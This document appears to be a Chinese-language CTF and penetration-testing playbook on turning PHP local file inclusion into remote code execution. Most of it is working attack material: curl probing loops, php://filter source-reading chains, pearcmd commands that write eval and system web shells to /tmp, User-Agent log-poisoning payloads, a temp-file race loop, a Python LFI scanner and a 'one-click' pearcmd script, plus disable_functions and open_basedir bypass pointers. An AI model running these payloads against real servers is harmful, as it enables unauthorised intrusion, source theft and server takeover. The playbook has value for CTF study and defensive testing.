---
title: LFI 到 RCE 的过滤链与提权路径
categories: ["web"]
topics: ["php://filter 链", "pearcmd 写文件", "日志投毒", "会话投毒", "临时文件竞争"]
signals: ["php://filter", "LFI", "PEAR", "convert.iconv", "本地文件包含", "日志投毒"]
load_when: 参数被拼进 include/require/file_get_contents，或出现 php://filter 需要绕过过滤时
---

# LFI 到 RCE 的过滤链与提权路径

> **适用版本**：PHP 5.3–8.x 各分支行为差异较大，凡涉及具体函数版本行为的结论以目标实测为准
> **最后更新**：2026-12-05
> **覆盖**：php://filter 链构造（iconv/convert）、pearcmd 写文件、日志/会话投毒、/proc/self/environ、临时文件竞争
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：URL 参数直接决定被包含的文件，例如 `?page=about.php`、`?lang=en`、`?tpl=home`。改动它能让页面内容变化（哪怕是报错变化）。

第二信号：参数里出现 `php://`、`file://`、`data://`、`zip://` 之一被接受，说明 `allow_url_include`/wrapper 未禁用，攻击面立刻扩大。

5 分钟命令清单：

```bash
# 1. 基础探测：相对路径 + 绝对路径 + wrapper
for p in "index" "../../../../etc/passwd" "/etc/passwd" "php://filter/convert.base64-encode/resource=index"; do
  printf '%-60s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://target.example/?page=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$p")"
done

# 2. 确认是否被 include（php filter 生效 = 真的被 PHP 解析）
curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=index.php" | head -c 300

# 3. 判断是否有后缀拼接（无后缀 vs 有 .php）
curl -s -o /dev/null -w '%{http_code}\n' "https://target.example/?page=../../../../etc/passwd%00"
# 4. 探测 filter 允许的字符（是否过滤 / 、: 、.）
curl -s -o /dev/null -w '%{http_code}\n' "https://target.example/?page=php%3a%2f%2ffilter%2fconvert.base64-encode%2fresource%3dindex"
```

| 现象 | 推断 |
| --- | --- |
| `php://filter` 返回 base64 且能解码出 `<?php` | 确认是 PHP include，且 wrapper 可用——最高价值信号 |
| `/etc/passwd` 能读但 filter 无效 | 可能是 `readfile`/`file_get_contents` 而非 include，或有字符过滤 |
| 报错含 `include(): Failed opening` | 确认 include，路径拼接规则可从报错里读出来 |
| 加了 `.php` 后缀才成功 | 存在后缀拼接，考虑 `%00` 截断（仅旧版本）或 `php://filter` + 后缀无害化 |
| 只允许 `php://filter`，`php://input` 被禁 | 走 filter 链本体或文件写入路径，别在 `input` 上耗时间 |
| 读 `/proc/self/environ` 返回空 | 环境变量不可控，转向日志/会话投毒 |

## 核心知识点

### php://filter 的基本语法与过滤链

语法：`php://filter/[read=<链>|write=<链>]/resource=<目标>`。`resource` 部分不写协议时按本地文件处理。

```php
// 读源码：base64 编码避免被当作 PHP 执行
php://filter/convert.base64-encode/resource=index.php

// 链式：先 rot13 再 base64（多用于绕过关键字检测）
php://filter/convert.base64-encode|convert.base64-decode/resource=index.php

// 写文件（配合包含执行或写 shell）
php://filter/write=convert.base64-decode/resource=shell.php
```

要点：当 `resource` 指向 `.php` 文件且直接 include 时，文件会被**执行**而不是显示；加 `convert.base64-encode` 后内容变成 base64 字符串，`<?php` 不再被解析，才能读到源码。

### iconv / convert 过滤链构造

`convert.iconv.X.Y` 会把字节流按编码 X 解码、按 Y 重新编码。当存在**字符过滤**（如禁 `<?php`、禁 `system`）时，可以用它做「无损变换」——先用特定编码把敏感字符串拆成非法字节而绕过正则，或用 `convert.base64-decode` 等把预置 payload 还原。

基础串：

```
php://filter/convert.iconv.UTF8.CSISO2022KR/resource=index.php
php://filter/convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.UTF7/resource=shell.php
```

生成任意内容的经典构造思路（「filter chain generator」类工具的原理）：

1. 选定一个能「吞掉前缀垃圾」的起点编码（如把前面的乱码归并成可丢弃字符）。
2. 用 `convert.base64-decode` 把中间一段 base64 还原成想要的字节（例如 `<` `?` `p` `h` `p`）。
3. 用 iconv 的 charset 转换吸收长度不匹配产生的填充字节。
4. 末端保证输出可被 include 正常解析（前缀用 `<?php` 或 `<?=` 包裹）。

```php
// 目标：在没有文件写入权限时，让 include 执行一段可控 PHP
// 关键在于先构造出 "<?php system($_GET[c]);?>" 的字节流
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7/resource=php://temp
```

**注意**：完整可用的链通常是几十层 iconv 拼接，长度可达数千字符，且强依赖目标 PHP 版本与 iconv 实现（glibc 版本影响部分转换表）。不要凭记忆手写，用生成器跑出来再实测。

### pearcmd 写文件（无文件上传时的落地点）

当 `register_argc_argv=On` 且 `pearcmd.php` 在 include_path 中（默认 `/usr/local/lib/php/` 或类似），可以用 `pearcmd` 的 CLI 参数实现写文件：

```php
?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1]);?>+/tmp/shell.php
```

原理：`pearcmd` 读取 `$_SERVER['argv']`，在 `config-create` 子命令下会把第二个参数的内容写入第三个参数指定的文件。要点：

- 需要 `register_argc_argv = On`（PHP 默认在生产配置中常为 Off）。
- 参数通过 query 传入时，PHP 会把 `+` 解析成 argv 分隔（`+` 等价空格）。
- 路径要猜准：`pearcmd.php` 位置随发行版而变，常见 `/usr/local/lib/php/pearcmd.php`、`/usr/share/php/pearcmd.php`。
- 写入的内容若含 `<?php`，注意目标文件路径必须可写且之后能被 include。

另一条同类路径是 `pearcmd` 的 `install`/`download` 子命令（需要外网可达），把远程包拉到本地。

### 日志 / 会话 / environ 投毒

| 载体 | 写入方式 | 读取路径 | 限制 |
| --- | --- | --- | --- |
| Apache access log | 请求 `GET /<?php system('id');?>`，UA 也常被记录 | `/var/log/apache2/access.log`、`/var/log/httpd/access_log` | 需要读权限；日志可能被轮转 |
| nginx access log | 同上，注意 URL 编码 | `/var/log/nginx/access.log` | 编码后的 `%3C` 不会还原 |
| SSH auth log | 用户名填 payload，失败登录也记录 | `/var/log/auth.log` | 需要 sshd 可达 |
| PHP session | 让 session 值含 payload（需能控制 session 内容） | `/var/lib/php/sessions/sess_<PHPSESSID>`、`/tmp/sess_<id>` | session 值会被序列化包裹，注意前缀 |
| `/proc/self/environ` | 控制 `User-Agent`/`Referer` 等环境变量（仅 CGI/FastCGI 某些配置） | `/proc/self/environ` | 现代 FPM 下常不可控 |
| `/proc/self/fd/N` | 上传文件后文件描述符仍打开 | `/proc/self/fd/3`… | 需要竞态，目标进程保持 fd |

日志投毒的注意点：payload 中不要有空格和引号（会被转义或截断），用 `${IFS}`、`$()` 或 base64 规避；同时确认日志路径与 PHP 进程权限匹配。

### 临时文件竞争

上传接口会把文件写到 `/tmp/phpXXXXXX`（PHP 上传临时文件，请求结束即删除）。若能 LFI，可在「上传进行中但未删除」的窗口读取它：

```bash
# 一边持续上传，一边疯狂尝试包含 /tmp/php*
while true; do
  curl -s -F "file=@shell.php" "https://target.example/upload.php" -o /dev/null &
  for i in $(seq 1 200); do
    curl -s "https://target.example/?page=/tmp/php${i}" | grep -q "PWNED" && echo "hit $i" && break 2
  done
done
```

变体：部分框架（如某些 Java/Spring）用 `MultipartFile` 时临时文件路径可预测；或利用 `php://temp`（内存流，通常不可跨请求）。

## 攻击链与解题流程

### Step 1 确认 LFI 与拼接规则

**目的**：搞清 include 的路径是怎么拼的（有无固定前缀、后缀）。

**命令**：
```bash
# 用报错反推
curl -s "https://target.example/?page=doesnotexist" | grep -iE "failed opening|include|require"
# 用 filter 确认后缀（如果能读 index 则无 .php 后缀；有后缀时 filter 的 resource 写 index 也能读到）
curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=index"
```

**前提**：错误显示开启，或 filter wrapper 可用。

**失败分支**：无报错且 filter 全禁 → 只能盲读，改用长度/状态码差异判断（见「常见变体」中的盲 LFI）。

### Step 2 读源码找下一跳

**目的**：获取应用源码，寻找上传点、可写目录、以及「哪里会有可控输入的日志」。

**命令**：
```bash
curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=index.php" \
  | base64 -d 2>/dev/null | head -60
# 批量拉常见文件
for f in index.php config.php upload.php login.php admin.php; do
  out=$(curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=$f")
  echo "$out" | base64 -d 2>/dev/null | grep -q "<?php" && echo "== $f" && echo "$out" | base64 -d | head -20
done
```

**前提**：filter 可用且无后缀问题。

**失败分支**：读不到时改用 `data://`（若 `allow_url_include=On`）直接执行，或找 `phpinfo` 确认配置。

### Step 3 选择落地点

**目的**：在「filter 链 / pearcmd / 日志投毒 / 临时文件」中选一条最可能成功的。

**命令**：
```bash
# 检查可写目录与 pearcmd 是否存在（能读即可）
for f in /usr/local/lib/php/pearcmd.php /usr/share/php/pearcmd.php; do
  curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=$f" | head -c 20; echo " <- $f"
done
curl -s "https://target.example/?page=php://filter/convert.base64-encode/resource=/tmp" | head -c 40
```

**前提**：Step 2 已拿到源码与目录结构信息。

**失败分支**：pearcmd 不存在 → 转向日志投毒；日志不可读 → 转向会话投毒或临时文件竞争（需要上传点）。

### Step 4 写入并执行

**目的**：把 payload 落到磁盘并让它被 include。

**命令**：
```bash
# pearcmd 路径
curl -s "https://target.example/?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=\`\$_GET[1]\`;?>+/tmp/sh.php"
curl -s "https://target.example/?page=/tmp/sh.php&1=id"

# 日志投毒路径
curl -s -A "<?php system(\$_GET['c']);?>" "https://target.example/" -o /dev/null
curl -s "https://target.example/?page=/var/log/nginx/access.log&c=id"
```

**前提**：Step 3 已确认对应前置条件（`register_argc_argv`、日志可读）。

**失败分支**：包含日志时报语法错误（payload 被日志格式包围）→ 改用 `<?=` 短标签或把 payload 拆在注释里；或日志中有 `<`/`?` 被转义。

### Step 5 验证 RCE 与提权

**目的**：确认命令执行，并评估下一步（读 flag、反弹 shell）。

**命令**：
```bash
curl -s "https://target.example/?page=/tmp/sh.php&1=id;uname%20-a;ls%20-la%20/"
curl -s "https://target.example/?page=/tmp/sh.php&1=cat%20/flag*"
```

**前提**：Step 4 已有可执行文件。

**失败分支**：命令无输出 → 检查 `disable_functions`（`system` 常被禁），改用 `file_get_contents` 读文件、`scandir` 列目录、或走 `LD_PRELOAD`/`fastcgi` 类更深的逃逸。

## 常见变体与绕过

- **后缀拼接 + `%00` 截断**：仅在 PHP 5.x 且 `magic_quotes` 关闭的旧环境生效；新版本只剩 `php://filter` 的前缀匹配可玩。
- **`php://filter` 的前缀匹配**：当代码是 `include $_GET['p'].'.php'` 时，`php://filter/.../resource=index` 仍能命中 `index.php`（因为 filter 会忽略后缀），这是最常见的一条实战技巧。
- **双重 URL 编码**：`%252e%252e%252f`，应用解一次、框架再解一次。
- **路径截断与长度限制**：老系统对路径长度有限制，用 `./././` 或超长串截掉后缀。
- **`/proc/self/cwd` 与 `/proc/self/root`**：绕过 open_basedir 的经典读法（新内核/新 PHP 多已修复，需实测）。
- **open_basedir 绕过**：`glob://`、`ini_set('open_basedir','..')`（老版本）、symlink 竞态。
- **`data://` / `expect://`**：依赖 `allow_url_include=On` 与扩展安装，实战少见但靶场常见。
- **`zip://` / `phar://`**：有上传点时可打包 payload；`phar://` 还能触发反序列化（不同于单纯的 LFI）。
- **盲 LFI**：无法回显时，用 `php://filter` 的 `resource` 存在性差异判断（存在→200，不存在→500），或结合 `error_log` 写文件。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 说明 |
| --- | --- | --- |
| python3 + requests | 批量探测与编码 | 需 `requests>=2.20` |
| php_filter_chain_generator | 生成 iconv 链 | 需 Python 3.8+，输出直接用 |
| curl（≥7.60） | 手工验证 | `--path-as-is` 保留原始编码 |
| Burp Suite Intruder | 路径字典爆破 | 商业/免费版均可 |

### LFI 探测脚本

```python
#!/usr/bin/env python3
"""探测 wrapper 可用性、字符过滤与常见敏感文件。"""
import sys, base64, urllib.parse, requests

BASE = sys.argv[1]                     # e.g. http://target/?page=
PARAM = sys.argv[2] if len(sys.argv) > 2 else ""

def get(payload):
    url = BASE + urllib.parse.quote(payload, safe="")
    try:
        r = requests.get(url, timeout=8, allow_redirects=False)
        return r.status_code, r.text
    except Exception as e:
        return None, str(e)

CASES = {
    "etc_passwd": "../../../../etc/passwd",
    "filter_php": "php://filter/convert.base64-encode/resource=index",
    "filter_plain": "php://filter/resource=index",
    "input": "php://input",
    "data": "data://text/plain,<?php phpinfo();?>",
    "proc_env": "/proc/self/environ",
    "nginx_log": "/var/log/nginx/access.log",
}

for name, payload in CASES.items():
    code, body = get(payload)
    hit = ""
    if name == "filter_php" and code == 200:
        try:
            dec = base64.b64decode(body.strip()[:800], validate=False).decode("utf-8", "ignore")
            hit = "DECODED <?php" if "<?php" in dec else "base64-len-ok"
        except Exception:
            pass
    elif name == "etc_passwd" and "root:x:0:0" in body:
        hit = "PASSWD READ"
    print(f"{name:14} {code} {len(body):7d} {hit}")
```

### pearcmd 一键尝试

```bash
T="https://target.example"
FILE="/usr/local/lib/php/pearcmd.php"
curl -s "$T/?+config-create+/&file=$FILE&/<?=eval(\$_POST[1]);?>+/tmp/p.php" -o /dev/null
curl -s -X POST -d '1=system("id");' "$T/?page=/tmp/p.php"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 直接 include `.php` 却想读源码 | 页面空白或显示执行结果 | 必须套 `convert.base64-encode` 再解码 |
| filter 链被后缀破坏 | `resource=index` 报文件不存在 | 确认最终路径是否被拼成 `index.php`；多数场景下 filter 会忽略后缀，可先不带扩展名试 |
| 误以为 `%00` 截断总有效 | 新版本 PHP 里返回空/报错 | PHP 5.3.4+ 起该行为被移除，只在极老环境试 |
| 日志投毒 payload 含空格被截断 | 日志里有 payload 但 include 报语法错误 | 用 `${IFS}`、`$()` 或 base64 替换空格；用 `<?=` 代替 `<?php ` |
| session 文件前缀未考虑 | 包含 session 文件后无输出 | session 值被序列化为 `key|s:len:"..."`，payload 需放在值里且长度字段正确 |
| 临时文件读完即删 | 竞态窗口极短，命中率低 | 并发上传 + 循环读，或先让上传失败（保留文件） |
| `open_basedir` 拦住路径 | 读 `/etc/passwd` 报 `open_basedir restriction` | 改用同 basedir 内文件，或试 `/proc/self/cwd` 系列 |
| `allow_url_include` 未开 | `data://`/`php://input` 全部失败 | 用 `phpinfo()` 或 filter 读 `php.ini` 确认 |

## 进阶方向

- **filter 链生成器原理**：理解「吞字节 / 补字节」两类操作如何组合出任意输出，能自己构造而不仅用现成脚本。
- **`phar://` 反序列化**：LFI 与反序列化的交汇点，注意 `phar` 需要文件操作触发。
- **FastCGI / PHP-FPM 攻击**：`fastcgi_finish_request` 与 `SCRIPT_FILENAME` 注入（需配合 SSRF 或 gopher），通常比 LFI 更深。
- **`LD_PRELOAD` 提权**：有命令执行但被 `disable_functions` 限制时的逃逸思路（需能上传 `.so` 且控制环境变量）。
- **盲 LFI 的侧信道**：用响应长度、时间差、错误信息差异做无回显读取，配合 `php://filter` 的 `resource` 存在性。

## 参考来源

1. PHP Manual — Wrappers: php:// — https://www.php.net/manual/en/wrappers.php.php（访问于 2026-12-05）
2. PHP Manual — Stream Filters — https://www.php.net/manual/en/filters.php（访问于 2026-12-05）
3. PHP Manual — convert.iconv / iconv 过滤器 — https://www.php.net/manual/en/filters.convert.php（访问于 2026-12-05）
4. OWASP — Testing for Local File Inclusion — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion（访问于 2026-12-05）
5. OWASP — Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-05）
6. CWE-98 — Improper Control of Filename for Include/Require Statement — https://cwe.mitre.org/data/definitions/98.html（访问于 2026-12-05）
7. PEAR Manual — pear command / config-create — https://pear.php.net/manual/en/guide.users.commandline.cli.php（访问于 2026-12-05）
8. PHP Manual — Handling file uploads（临时文件与 move_uploaded_file） — https://www.php.net/manual/en/features.file-upload.php（访问于 2026-12-05）
9. PortSwigger — File path traversal — https://portswigger.net/web-security/file-path-traversal（访问于 2026-12-05）
